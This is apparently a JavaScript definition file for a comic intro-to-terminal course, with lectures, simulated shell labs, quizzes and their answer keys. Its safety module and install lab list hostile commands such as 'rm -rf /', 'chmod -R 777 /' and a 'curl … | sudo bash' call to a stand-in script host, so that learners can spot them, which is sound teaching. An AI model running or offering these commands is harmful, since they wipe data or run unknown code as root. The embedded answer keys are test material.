// CS 105: Terminal Commands for the Overconfident (Duke Sudo, TA Fixwell)
// Real skill: the Linux/macOS command line. Paths and navigation, files and folders, reading and
// searching text, redirection and pipes, permissions and sudo, and safety (never run commands you
// do not understand). The terminal lab is a safe, simulated shell (src/engine/labs/shell.js).
import { mcq, tf, fill, match, order, lec, read, slides, video, anim, diagram, assign, lab, forum, quiz, exam, module, badge } from '../kit.js';

const svg = (vb, inner) => `<svg viewBox="${vb}" role="img">${inner}</svg>`;
const box = (x, y, w, h, t, c = 0) => `<rect x="${x}" y="${y}" width="${w}" height="${h}" rx="8" class="an-box an-c${c}"/><text x="${x + w / 2}" y="${y + h / 2 + 5}" text-anchor="middle" class="an-t">${t}</text>`;
const line = (x1, y1, x2, y2) => `<path d="M${x1} ${y1} V${(y1 + y2) / 2} H${x2} V${y2}" class="an-wire"/>`;

const TREE = svg('0 0 620 250', `
  ${box(270, 10, 80, 34, '/', 0)}
  ${line(310, 44, 120, 70)}${line(310, 44, 310, 70)}${line(310, 44, 500, 70)}
  ${box(80, 70, 80, 34, 'home', 1)}${box(270, 70, 80, 34, 'tmp', 1)}${box(460, 70, 80, 34, 'etc', 1)}
  ${line(120, 104, 120, 130)}${box(70, 130, 100, 34, 'duke', 2)}
  ${line(120, 164, 60, 190)}${line(120, 164, 180, 190)}
  ${box(10, 190, 100, 34, 'Desktop', 3)}${box(130, 190, 110, 34, 'notes.txt', 4)}
  <text x="300" y="150" class="an-s">absolute path: /home/duke/notes.txt</text>
  <text x="300" y="172" class="an-s">from /home/duke, relative path: notes.txt</text>
  <text x="300" y="194" class="an-s">~ is your home folder · .. is the folder above · . is here</text>`);

const PERMS = svg('0 0 620 170', `
  <text x="20" y="30" class="an-t">-rwxr-xr--  duke  notes.sh</text>
  ${box(20, 50, 60, 34, '-', 4)}${box(90, 50, 150, 34, 'rwx (owner)', 0)}${box(250, 50, 150, 34, 'r-x (group)', 1)}${box(410, 50, 150, 34, 'r-- (others)', 2)}
  <text x="310" y="120" text-anchor="middle" class="an-s">r = read (4) · w = write (2) · x = execute (1)</text>
  <text x="310" y="145" text-anchor="middle" class="an-s">rwx = 7, r-x = 5, r-- = 4 → chmod 754 notes.sh</text>`);

const PIPE = svg('0 0 620 120', `
  ${box(10, 40, 150, 40, 'cat notes.txt', 0)}<text x="185" y="66" class="an-t">|</text>${box(210, 40, 170, 40, 'grep exam', 1)}<text x="405" y="66" class="an-t">&gt;</text>${box(430, 40, 180, 40, 'exam_lines.txt', 2)}
  <text x="310" y="108" text-anchor="middle" class="an-s">The output of one command becomes the input of the next. &gt; saves the final output to a file.</text>`);

const q = {
  m1: [
    mcq('What does **pwd** show?', ['The folder you are in now', 'Your password', 'Running programs', 'Free disk space'], 0, 'print working directory.'),
    mcq('You are in /home/duke/Desktop. **cd ..** takes you to…', ['/home/duke', '/', '/home', 'Desktop again'], 0, '.. is the parent folder.'),
    match('Match the symbol to its meaning.', [['~', 'your home folder'], ['..', 'the folder above'], ['.', 'the current folder'], ['/', 'the root of everything']]),
    tf('A path that starts with / is an absolute path.', true),
    mcq('Which shows hidden files (names starting with a dot)?', ['ls -a', 'ls -h', 'ls hidden', 'show all'], 0),
  ],
  m2: [
    mcq('Which makes a new folder called notes?', ['mkdir notes', 'touch notes', 'new notes', 'cd notes'], 0),
    mcq('mv a.txt school/ does what?', ['Moves a.txt into the school folder', 'Copies it', 'Deletes it', 'Renames school'], 0),
    mcq('How do you rename old.txt to new.txt?', ['mv old.txt new.txt', 'rename old.txt', 'cp old.txt', 'rm old.txt new.txt'], 0),
    tf('Files deleted with rm go to the Trash, so you can get them back.', false, 'rm deletes immediately. There is no trash can.'),
    mcq('cp -r photos backup does what?', ['Copies the whole photos folder to backup', 'Deletes photos', 'Moves photos', 'Nothing'], 0, '-r means recursive: the folder and everything inside.'),
  ],
  m3: [
    tf('Never run a command someone sent you unless you understand what it does.', true, 'Duke Sudo learned this one keystroke before Enter.'),
    mcq('What does rm -rf / try to do?', ['Delete everything on the system, without asking', 'Clean the trash', 'Repair the disk', 'Restart'], 0, '-r recursive, -f force (no questions), / everything.'),
    mcq('Before running rm -r on a folder, the safest habit is…', ['ls it first to see exactly what is inside', 'Add sudo', 'Run it twice', 'Close your eyes'], 0),
    mcq('curl some-site.xyz/script.sh | sudo bash means…', ['Download a script and run it as admin, without reading it first', 'Check the weather', 'Update the system safely', 'Nothing'], 0),
  ],
  m4: [
    mcq('What does **grep exam notes.txt** do?', ['Shows the lines of notes.txt that contain "exam"', 'Deletes "exam"', 'Counts files', 'Opens a browser'], 0),
    mcq('echo hi > a.txt versus echo hi >> a.txt:', ['> replaces the file, >> adds to the end', 'They are the same', '>> replaces, > adds', 'Both delete it'], 0),
    mcq('What does the | (pipe) do?', ['Sends one command\'s output into the next command', 'Stops the program', 'Comments the line', 'Runs as admin'], 0),
    fill('Which command shows only the first lines of a file? (one word)', ['head'], 'tail shows the last lines.'),
    mcq('find . -name "*.pdf" lists…', ['Every PDF in this folder and the ones inside it', 'Only the first PDF', 'PDFs on the internet', 'Nothing'], 0),
  ],
  m5: [
    mcq('In -rwxr-xr--, what can "others" do?', ['Only read', 'Read and write', 'Everything', 'Nothing'], 0),
    fill('What number is rwx for chmod? (one digit)', ['7'], 'r 4 + w 2 + x 1.'),
    mcq('What does sudo do?', ['Runs the command as the administrator (root)', 'Makes it faster', 'Undoes the last command', 'Logs you out'], 0),
    tf('You should use sudo only when a command really needs admin rights.', true),
  ],
  m6: [
    mcq('Ctrl+C in the terminal…', ['Stops the running command', 'Copies text', 'Closes the computer', 'Clears the screen'], 0),
    mcq('The Up arrow…', ['Brings back your previous command', 'Scrolls the internet', 'Deletes a line', 'Runs sudo'], 0),
    mcq('Tab while typing a file name…', ['Auto-completes it', 'Inserts 4 spaces', 'Deletes it', 'Runs it'], 0),
    tf('man ls shows the manual for ls (press q to quit).', true),
  ],  m7: [
    mcq('On Ubuntu, which installs git?', ['sudo apt install git', 'install git.exe', 'git --install', 'download git'], 0),
    match('Match the package manager to the system.', [['apt', 'Ubuntu / Debian Linux'], ['brew', 'macOS (Homebrew)'], ['winget', 'Windows']]),
    tf('Package managers are safer than random download sites because they install from trusted repositories.', true),
    mcq('Before apt install on Ubuntu you usually run…', ['sudo apt update (refresh the package list)', 'rm -rf /', 'reboot', 'chmod 777 /'], 0),
  ],
  m8: [
    mcq('A script will not run: "Permission denied". Fix?', ['chmod +x script.sh, then ./script.sh', 'sudo rm script.sh', 'Rename it to .exe', 'Restart'], 0),
    mcq('What is the first line #!/bin/bash called?', ['The shebang: it says which program runs the script', 'A comment for TA Fixwell', 'An error', 'A hashtag'], 0),
    tf('Lines starting with # in a script are comments and are not run.', true),
    fill('Which command runs hello.sh without making it executable? (two words, like: bash file.sh)', ['bash hello.sh', 'sh hello.sh'], ''),
  ],
};

const DESK = { 'Desktop/final_FINAL_v3(2).pdf': '%PDF', 'Desktop/notes.txt': 'exam on monday\nfeed the owl\nexam room 204\nreturn library books\n', 'Desktop/sunglasses.png': 'png', 'Desktop/old_stuff': null, 'Desktop/old_stuff/2019.txt': 'ancient' };

export default {
  code: 'CS 105',
  slug: 'cs105',
  title: 'Terminal Commands for the Overconfident',
  instructor: 'sudo',
  credits: 3,
  kind: 'real',
  category: 'Faculty of Elevated Privileges',
  banner: 'linear-gradient(135deg,#1B1F2A,#0F4C5C)',
  description: 'A real intro to the Linux and macOS terminal, taught by Duke Sudo, a "hacker" who wears sunglasses indoors and puts sudo in front of everything, including his lunch order. He is the bad example. TA Fixwell stands by with her hand over your Enter key. Practise every command in a safe simulated terminal: navigation, files, searching, pipes, permissions and the commands you must never run.',
  skill: 'Use the Linux/macOS command line confidently and safely: navigate paths, create, move, copy and delete files, read and search text, use redirection and pipes, understand permissions and sudo, and recognise dangerous commands.',
  rejection: 'bash: enroll: command not found. (Duke Sudo tried "sudo enroll". It did not help.)',
  announcements: [
    { by: 'sudo', title: 'Welcome', body: 'Welcome, future hackers. Rule one: put sudo in front of everything. TA Fixwell says rule one is wrong. Rule two: listen to TA Fixwell. We are still discussing rule one.' },
    { by: 'fixwell', title: 'TA rule', body: 'If you ever see rm -rf followed by / or ~ in this course, raise your hand. I will come. Duke will also come, once he finds the door with his sunglasses on.\n\nThe labs use a simulated terminal: nothing you type can break a real computer. Practise there first.' },
    { by: 'fixwell', title: 'Where to practise for real', body: 'macOS: open Terminal. Linux: any terminal. Windows: install WSL (Windows Subsystem for Linux) or use Git Bash. The commands in this course are the same everywhere.' },
  ],
  participants: ['sudo', 'fixwell', 'gary'],
  gradeFlavor: { letter: 'A (no sudo required)', comment: 'You ran every command because you understood it, not because someone told you to. Duke Sudo is taking notes.' },
  badges: [
    badge('cs-cd', '📂', 'cd ..', 'Finished the navigation lab.', 'lab:cs105-m1-4'),
    badge('cs-fixwell', '✋', 'Fixwell\'s Hand', 'Finished the dangerous-commands module without deleting anything.', 'module:3'),
    badge('cs-pipe', '🔗', 'Pipe Dream', 'Perfect score on the text and pipes quiz.', 'perfect:cs105-m4-5'),
    badge('cs-pass', '⌨', 'Calmly Confident', 'Passed CS 105. You now read commands before you run them.', 'finish'),
  ],
  modules: [
    // ---------------------------------------------------------------- 1
    module('Where am I? Paths and navigation', 'The filesystem tree, absolute and relative paths, pwd, ls and cd.', [
      lec('Lecture 1: The terminal is just text Finder', `The terminal does what Finder or File Explorer does, by typing. Everything lives in one big **tree** of folders (Linux calls them **directories**), starting at the root **/**.

~~~
pwd          # print working directory: where am I?
ls           # list what is here
ls -l        # long list: permissions, size, name
ls -a        # include hidden files (names starting with .)
cd Desktop   # go into Desktop
cd ..        # go up one folder
cd ~         # go home (just "cd" also works)
cd /tmp      # go to an absolute path
~~~

**Absolute path:** starts with {{/}} and works from anywhere: {{/home/duke/notes.txt}}.
**Relative path:** starts from where you are: {{notes.txt}}, {{../Desktop}}.

Special names: {{~}} your home, {{..}} the folder above, {{.}} the current folder.

**Tip:** press **Tab** to auto-complete names, and the **Up arrow** to bring back the last command.`),
      diagram('Diagram: the filesystem tree', TREE),
      video('Video: The 50 most popular Linux and terminal commands (freeCodeCamp)', 'ZtqBQ68cfJc', 'A full beginner course. Watch the first part on navigation now, the rest as you go.'),
      lab('Lab 1: Find your way around', 'shell', { user: 'duke', fs: DESK, tasks: [
        { title: 'Where am I?', text: 'Print the folder you are in.', check: (s) => [s.hist.includes('pwd'), 'Type pwd and press Enter.'], hint: 'pwd' },
        { title: 'Into the Desktop', text: 'Go into Desktop and list what is there.', check: (s) => [s.cwd.endsWith('/Desktop') && s.hist.some((h) => /^ls\b/.test(h)), 'Use cd Desktop, then ls.'], hint: 'cd Desktop, then ls' },
        { title: 'Up and home', text: 'Go into Desktop/old_stuff, then come back up to your home folder using .. (not cd ~).', check: (s) => [s.hist.some((h) => /old_stuff/.test(h)) && s.hist.some((h) => /\.\./.test(h)) && s.cwd === s.home, 'Get into old_stuff, then use cd .. (or cd ../..) until pwd shows /home/duke.'], hint: 'cd Desktop/old_stuff, then cd ../..' },
        { title: 'Hidden files', text: 'Show the hidden file in your home folder (it starts with a dot).', fs: { ...DESK, '.secret_sunglasses_list': 'pair 1: indoor\npair 2: also indoor\n' }, check: (s) => [s.hist.some((h) => /^ls\s+.*-\w*a/.test(h) || /^ls -a/.test(h)), 'ls has a flag that shows hidden files.'], hint: 'ls -a' },
      ] }, 'A safe simulated terminal. Nothing you type here touches a real computer.'),
      quiz('Quiz 1: Navigation', q.m1, { time: 240 }),
    ]),
    // ---------------------------------------------------------------- 2
    module('Making, moving and copying', 'mkdir, touch, mv, cp, rm and rmdir, and organising a messy Desktop.', [
      lec('Lecture 2: Files and folders', `~~~
mkdir school             # make a folder
mkdir -p a/b/c           # make nested folders in one go
touch notes.txt          # make an empty file (or update its time)
cp notes.txt copy.txt    # copy a file
cp -r school backup      # copy a whole folder (-r = recursive)
mv notes.txt school/     # move into a folder
mv old.txt new.txt       # rename (move to a new name)
rm copy.txt              # delete a file. No trash can.
rmdir empty_folder       # delete an EMPTY folder
rm -r folder             # delete a folder and everything in it
~~~

**Spaces in names** confuse the shell: {{my notes.txt}} is two names. Use quotes, {{"my notes.txt"}}, or better, avoid spaces: {{my_notes.txt}}.

**Wildcards:** {{*}} matches anything. {{mv *.pdf school/}} moves every PDF. {{ls *.txt}} lists every text file. Powerful, and dangerous with rm.`),
      lab('Lab 2: Clean Duke\'s Desktop', 'shell', { user: 'duke', fs: DESK, cwd: 'Desktop', tasks: [
        { title: 'A school folder', text: 'In Desktop, make a folder called school.', check: (s) => [s.isDir(s.abs('~/Desktop/school')), 'mkdir school'], hint: 'mkdir school' },
        { title: 'File the PDF', text: 'Make the school folder, then move final_FINAL_v3(2).pdf into it.', check: (s) => [s.isFile(s.abs('~/Desktop/school/final_FINAL_v3(2).pdf')) && !s.exists('~/Desktop/final_FINAL_v3(2).pdf'), 'mkdir school, then mv the PDF into school/ (use quotes or Tab, the name has brackets).'], hint: 'mkdir school, then: mv "final_FINAL_v3(2).pdf" school/' },
        { title: 'A proper name', text: 'Rename notes.txt to exam_notes.txt.', check: (s) => [s.isFile(s.abs('~/Desktop/exam_notes.txt')) && !s.exists('~/Desktop/notes.txt'), 'mv old_name new_name'], hint: 'mv notes.txt exam_notes.txt' },
        { title: 'Back it up', text: 'Copy notes.txt to backup_notes.txt, keeping the original.', check: (s) => [s.isFile(s.abs('~/Desktop/backup_notes.txt')) && s.isFile(s.abs('~/Desktop/notes.txt')), 'cp source destination'], hint: 'cp notes.txt backup_notes.txt' },
        { title: 'Delete the old stuff', text: 'Delete the old_stuff folder and the file inside it. (Check what is inside first with ls.)', check: (s) => [!s.exists('~/Desktop/old_stuff') && s.hist.some((h) => /^ls\b.*old_stuff/.test(h)), 'First ls old_stuff, then rm -r old_stuff.'], hint: 'ls old_stuff, then rm -r old_stuff' },
      ] }),
      quiz('Quiz 2: Files and folders', q.m2, { time: 240 }),
    ], { surprise: { type: 'noshow', text: 'Duke Sudo did not come to lecture. He tried to sudo the door open. TA Fixwell is teaching instead.', item: 0 } }),
    // ---------------------------------------------------------------- 3
    module('The dangerous ones', 'rm -rf, sudo, piping scripts from the internet, and the rule that saves you.', [
      lec('Lecture 3: rm, and the day Duke almost did it', `{{rm file.txt}} deletes a file. **There is no trash can.** It is gone.

{{rm -r folder}} deletes a folder and everything inside it. {{-f}} means "force": no questions, no warnings.

One day a stranger on a forum told Duke Sudo to type a command that deletes all system files, "to make the laptop faster". Duke typed it, with sudo in front, naturally. His finger was on Enter. TA Fixwell said "DUKE." He stopped.

**The rule:** never run a command you do not understand, especially one someone sent you. Commands to be very suspicious of:

- {{rm -rf /}} or {{rm -rf ~}} or {{rm -rf *}} in the wrong folder: deletes everything.
- {{sudo}} anything you did not write yourself: runs with full admin power.
- {{curl ... | bash}} or {{| sudo bash}}: downloads a script and runs it **without you reading it**.
- {{chmod -R 777 /}}: gives everyone permission to change everything.
- Anything with {{dd}} or {{mkfs}}: can wipe a whole disk.

**Habits that save you:** {{pwd}} before deleting, {{ls}} the exact thing first, avoid {{*}} with rm, read every command you paste, and keep backups.`),
      read('Reading: TA Fixwell\'s incident report', 'Time: lunch. Location: the Building B library. Duke had the command typed, with sudo in front. Sunglasses on. Finger over Enter. I said "DUKE." He stopped. He asked why. I said "because it deletes everything". He said "but the forum said it makes the laptop faster". I said "an empty laptop is technically very fast". He thought about that for a long time. Lesson: read every command before you run it, and do not take speed tips from strangers.'),
      lab('Lab 3: Fixwell\'s hand on the Enter key', 'sorter', { title: 'Safe or dangerous?', buckets: ['Safe to run', 'Do NOT run (or read very carefully first)'], cards: [
        { text: 'ls -la', bucket: 0, why: 'Only lists files.' },
        { text: 'pwd', bucket: 0, why: 'Only prints where you are.' },
        { text: 'rm -rf /', bucket: 1, why: 'Tries to delete everything on the system.' },
        { text: 'rm -rf ~', bucket: 1, why: 'Deletes your entire home folder: documents, photos, everything.' },
        { text: 'curl http://free-ram.xyz/boost.sh | sudo bash', bucket: 1, why: 'Runs an unknown script as admin without reading it.' },
        { text: 'mkdir backup', bucket: 0, why: 'Just makes a folder.' },
        { text: 'sudo chmod -R 777 /', bucket: 1, why: 'Breaks the security of the whole system.' },
        { text: 'cat notes.txt', bucket: 0, why: 'Only shows a file.' },
        { text: 'rm *  (in your home folder)', bucket: 1, why: 'Deletes every file in that folder.' },
      ] }, 'Tap a command, then the box. TA Fixwell is watching.'),
      assign('Assignment: explain before you run', 'Explain in your own words what each one does: {{cd ..}}, {{ls -la}}, {{rm -r notes}}, {{curl site.com/x.sh | bash}}. Then say which ones you would NOT run if a stranger in a group chat sent them, and why.', { min: 50, keywords: ['delete', 'folder', 'list', 'script', 'run', 'never'] }),
      quiz('Quiz 3: Danger', q.m3, { time: 240 }),
    ]),
    // ---------------------------------------------------------------- 4
    module('Reading and searching text', 'cat, head, tail, wc, grep, find, and redirection with > and >>.', [
      lec('Lecture 4: Text is everything', `Most configuration files, logs and notes are plain text. The terminal is great at them.

~~~
cat notes.txt              # print the whole file
head -n 5 notes.txt        # first 5 lines
tail -n 5 notes.txt        # last 5 lines (great for logs)
wc -l notes.txt            # count lines
grep exam notes.txt        # lines that contain "exam"
grep -i exam notes.txt     # same, ignoring upper/lower case
find . -name "*.pdf"       # every PDF here and in subfolders
~~~

**Redirection** saves output to a file:

~~~
echo "buy water" > todo.txt     # > creates or REPLACES the file
echo "call Gary" >> todo.txt    # >> ADDS to the end
~~~

**Pipes** send one command's output into another: {{cat notes.txt | grep exam}}, {{ls | grep pdf}}. Chain small tools together: that is the whole philosophy of Unix.`),
      diagram('Diagram: a pipe and a redirect', PIPE),
      lab('Lab 4: Search like Fixwell', 'shell', { user: 'duke', fs: { ...DESK, 'Desktop/log.txt': 'boot ok\nwifi ok\nerror: disk almost full\nlogin duke\nerror: printer on fire\nshutdown\n' }, cwd: 'Desktop', tasks: [
        { title: 'Read the notes', text: 'Show the whole content of notes.txt.', check: (s) => [s.hist.some((h) => /^cat\s+notes\.txt/.test(h)), 'cat filename'], hint: 'cat notes.txt' },
        { title: 'Find the exam lines', text: 'Show only the lines of notes.txt that contain "exam".', check: (s) => [s.hist.some((h) => /grep.*exam.*notes\.txt|cat notes\.txt\s*\|\s*grep\s+exam/.test(h)), 'grep word file'], hint: 'grep exam notes.txt' },
        { title: 'Errors only, saved', text: 'Save just the error lines of log.txt into a new file called errors.txt.', check: (s) => [s.isFile(s.abs('~/Desktop/errors.txt')) && s.read('~/Desktop/errors.txt').trim() === 'error: disk almost full\nerror: printer on fire', 'Use grep to pick the error lines from log.txt, and > to save them into errors.txt.'], hint: 'grep error log.txt > errors.txt' },
        { title: 'A to-do list', text: 'Make todo.txt with two lines: "buy water" then "call Gary". Use > for the first and >> for the second.', check: (s) => [s.isFile(s.abs('~/Desktop/todo.txt')) && s.read('~/Desktop/todo.txt').trim() === 'buy water\ncall Gary', 'echo "buy water" > todo.txt, then echo "call Gary" >> todo.txt'], hint: 'echo "buy water" > todo.txt' },
      ] }),
      video('Video: Linux file permissions explained (Linux for Noobs)', 'SDQr0xY2obY', 'Preview for next module: rwx and chmod.'),
      quiz('Quiz 4: Text and pipes', q.m4, { time: 300 }),
    ], { surprise: { type: 'pop', text: 'Duke Sudo announced a pop quiz. Then he tried to run it with sudo.', quiz: quiz('Pop quiz: redirection', [
      mcq('echo hi > a.txt run twice leaves a.txt with…', ['one line "hi"', 'two lines', 'nothing'], 0, '> replaces the file each time.'),
      tf('ls | grep pdf shows only the names containing "pdf".', true),
    ], { time: 90, tries: 1 }) } }),
    // ---------------------------------------------------------------- 5
    module('Permissions and sudo', 'Who may read, write and run a file, chmod, and when admin rights are really needed.', [
      lec('Lecture 5: rwx', `{{ls -l}} shows something like {{-rwxr-xr--}} at the start of each line.

- The first character: {{-}} for a file, {{d}} for a directory.
- Then three groups of three: the **owner**, the **group**, and **others**.
- In each group: **r** read, **w** write, **x** execute (run it as a program, or enter it if it is a folder).

**chmod** changes permissions:

~~~
chmod +x script.sh     # let it be run as a program
chmod 644 notes.txt    # owner rw, everyone else read only
chmod 755 script.sh    # owner rwx, everyone else r-x
~~~

The numbers: r = 4, w = 2, x = 1, added up for each group. 7 = rwx, 6 = rw-, 5 = r-x, 4 = r--.

**sudo** runs one command as **root**, the administrator, who can do anything. Installing software ({{sudo apt install git}}) needs it. Your own files never should. "Permission denied" is often a sign you are in the wrong place, not that you need sudo.`, { fix: 'Correction by TA Fixwell: Duke Sudo says "sudo makes it work". It does not. sudo makes a command powerful. A command that was wrong without sudo is now wrong with full admin rights.' }),
      diagram('Diagram: reading a permission string', PERMS),
      quiz('Quiz 5: Permissions', q.m5, { time: 240 }),
    ], { surprise: { type: 'moved7pm', text: 'ADVISOR-9000 moved this module to 7:00 PM. You do not have permission to change that (chmod does not work on ADVISOR-9000).' } }),
    // ---------------------------------------------------------------- 6
    module('Power habits and the final project', 'Shortcuts, help pages, history, and one full clean-up done properly.', [
      lec('Lecture 6: Work like TA Fixwell', `- **Tab** auto-completes file and folder names. Press it twice to see the options.
- **Up / Down arrows** go through your previous commands. {{history}} lists them.
- **Ctrl+C** stops whatever is running. **Ctrl+L** (or {{clear}}) clears the screen.
- **man command** opens the manual (q to quit). {{command --help}} gives a short version.
- **Read error messages.** "No such file or directory" means a typo or the wrong folder: check with {{pwd}} and {{ls}}.
- **One step at a time:** list it, then copy or move it, then check it worked, then (and only then) delete the old one.`),
      lab('Final lab: The Desktop That Time Forgot', 'shell', { user: 'duke', fs: { 'Desktop/final_FINAL_v3(2).pdf': '%PDF', 'Desktop/final_v2.pdf': '%PDF', 'Desktop/hacker_wallpaper.png': 'png', 'Desktop/sunglasses_selfie.png': 'png', 'Desktop/notes.txt': 'exam monday\n', 'Desktop/todo.txt': 'buy more sunglasses\n' }, cwd: 'Desktop', tasks: [
        { title: 'Organise everything', text: 'In Desktop: make folders pdfs, images and text. Move every .pdf into pdfs, every .png into images and every .txt into text. Leave nothing loose on the Desktop except the three folders.', check: (s) => {
          const d = '/home/duke/Desktop';
          const loose = s.kids(d).filter((k) => !['pdfs', 'images', 'text'].includes(k));
          const ok = ['final_FINAL_v3(2).pdf', 'final_v2.pdf'].every((f) => s.isFile(`${d}/pdfs/${f}`)) && ['hacker_wallpaper.png', 'sunglasses_selfie.png'].every((f) => s.isFile(`${d}/images/${f}`)) && ['notes.txt', 'todo.txt'].every((f) => s.isFile(`${d}/text/${f}`));
          return [ok && !loose.length, loose.length ? `Still loose on the Desktop: ${loose.join(', ')}` : 'Some files are not in the right folder yet.'];
        }, hint: 'mkdir pdfs images text, then mv the files one by one (or with wildcards: mv *.pdf pdfs/).' },
        { title: 'Check your work', text: 'Use find to list every .txt file under Desktop.', check: (s) => [s.hist.some((h) => /^find\b.*-name\s+["']?\*\.txt/.test(h)), 'find . -name "*.txt"'], hint: 'find . -name "*.txt"' },
      ] }, 'Do it the safe way: make the folders, move, check.'),
      forum('Forum: your most useful command', 'Share one command you will actually use (and what it does). No rm -rf. Duke Sudo will try every one of them, with sudo in front, so be responsible.'),
      quiz('Quiz 6: Habits', q.m6, { time: 240 }),
    ]),
    // ---------------------------------------------------------------- 7
    module('Installing software the terminal way', 'Package managers: apt, brew and winget, and trusting sources.', [
      lec('Lecture 7: One command instead of ten websites', `A **package manager** installs, updates and removes software from a trusted catalogue, with one command.

~~~
# Ubuntu / Debian
sudo apt update            # refresh the list of packages
sudo apt install git       # install
sudo apt upgrade           # update everything
sudo apt remove git        # uninstall

# macOS (after installing Homebrew from brew.sh)
brew install git
brew upgrade

# Windows (built into Windows 10/11)
winget install Git.Git
winget upgrade --all
~~~

**Why it is safer:** packages come from the system's official repositories, are signed, and update together. Compare that with downloading "git-setup-FREE.exe" from a random site.

**sudo** is needed for apt because it changes the whole system. Brew and winget usually do not need it. Only add extra repositories or "curl | bash" installers from the tool's own official website, and read them first.`, { fix: 'Correction by TA Fixwell: Duke installed 14 packages because a forum post said so. 13 of them were terminal themes, all black with green text. Install what you need, from the official name, and nothing else.' }),
      lab('Lab 7: Safe install or not?', 'sorter', { title: 'Would you run this install?', buckets: ['Fine to run', 'Do NOT run (or check first)'], cards: [
        { text: 'sudo apt install python3', bucket: 0, why: 'Official Ubuntu package.' },
        { text: 'brew install node', bucket: 0, why: 'Official Homebrew formula.' },
        { text: 'winget install Git.Git', bucket: 0, why: 'The official Git package for Windows.' },
        { text: 'curl http://free-tools.xyz/install.sh | sudo bash', bucket: 1, why: 'Unknown site, no https, runs as root without reading it.' },
        { text: 'sudo apt install ./sent-in-a-group-chat.deb', bucket: 1, why: 'A package file from a chat: not from a trusted repository.' },
        { text: 'sudo apt update', bucket: 0, why: 'Only refreshes the package list.' },
      ] }),
      quiz('Quiz 7: Installing', q.m7, { time: 240 }),
    ]),
    // ---------------------------------------------------------------- 8
    module('Your first script', 'Shebang, comments, chmod +x and running ./script.sh.', [
      lec('Lecture 8: Write it once, run it forever', `A **shell script** is a text file of commands that run in order. Instead of typing the same five commands every day, you type one.

~~~
#!/bin/bash
# backup.sh: copy my notes into a backup folder
mkdir -p backup
cp notes.txt backup/
echo "Backup done"
~~~

- **Line 1, the shebang** ({{#!/bin/bash}}) says which program runs the file.
- Lines starting with **#** are comments.
- Make it executable once: {{chmod +x backup.sh}}. Then run it: {{./backup.sh}}. The **./** means "the file in this folder".
- Or run it without chmod: {{bash backup.sh}}.

{{ls -l}} shows **-rwxr-xr-x** once it is executable (the x).

**Rule from module 3 still applies:** read a script before you run it, especially one you did not write.`),
      lab('Lab 8: Duke\'s backup script', 'shell', { user: 'duke', fs: { 'notes.txt': 'exam on monday\n', 'backup.sh': '#!/bin/bash\n# copy my notes into backup/\nmkdir -p backup\ncp notes.txt backup/\necho "Backup done"\n' }, tasks: [
        { title: 'Read it first', text: 'Show the contents of backup.sh before running anything.', check: (s) => [s.hist.some((h) => /^(cat|head|less|more)\s+backup\.sh/.test(h)), 'Use cat backup.sh.'], hint: 'cat backup.sh' },
        { title: 'Permission denied', text: 'Try to run it with ./backup.sh. It will refuse. Then make it executable and run it so the backup folder appears.', check: (s) => [s.isFile(s.abs('~/backup/notes.txt')) && s.hist.some((h) => /^chmod\s+(\+x|[0-7]{3})\s+backup\.sh/.test(h)), 'chmod +x backup.sh, then ./backup.sh'], hint: './backup.sh  →  chmod +x backup.sh  →  ./backup.sh' },
        { title: 'Write your own', text: 'Create hello.sh that prints a line (use echo "…" > hello.sh), then run it with bash hello.sh.', fs: {}, check: (s) => [s.isFile(s.abs('~/hello.sh')) && /echo/.test(s.read('~/hello.sh')) && s.hist.some((h) => /^(bash|sh)\s+hello\.sh/.test(h) || /^\.\/hello\.sh/.test(h)), 'Write an echo line into hello.sh, then bash hello.sh.'], hint: 'echo \'echo "hello from Building B"\' > hello.sh   then   bash hello.sh' },
      ] }, 'The simulator runs scripts line by line. It does not do variables or loops, real bash does.'),
      forum('Forum: your first useful script', 'Share a short script you would actually use (no rm -rf, no sudo). Duke Sudo will run all of them, so TA Fixwell will read them first.'),
      quiz('Quiz 8: Scripts', q.m8, { time: 240 }),
    ]),
  ],
  midterm: exam('CS 105 Midterm: Modules 1–3', [
    q.m1[0], q.m1[1], q.m1[2], q.m1[3], q.m2[0], q.m2[1], q.m2[2], q.m2[3], q.m3[0], q.m3[1], q.m3[2], q.m3[3],
  ], { time: 900, tries: 2, after: 3 }),
  final: exam('CS 105 Final Exam', [
    q.m1[4], q.m2[4], q.m4[0], q.m4[1], q.m4[2], q.m4[3], q.m4[4], q.m5[0], q.m5[1], q.m5[2], q.m5[3], q.m6[0], q.m6[1], q.m6[2], q.m6[3], ...q.m7, ...q.m8,
    order('Safe clean-up order:', ['pwd and ls to check where you are', 'Copy or move the files', 'ls to check they arrived', 'Only then delete the old copies']),
  ], { time: 1500, tries: 2 }),
};
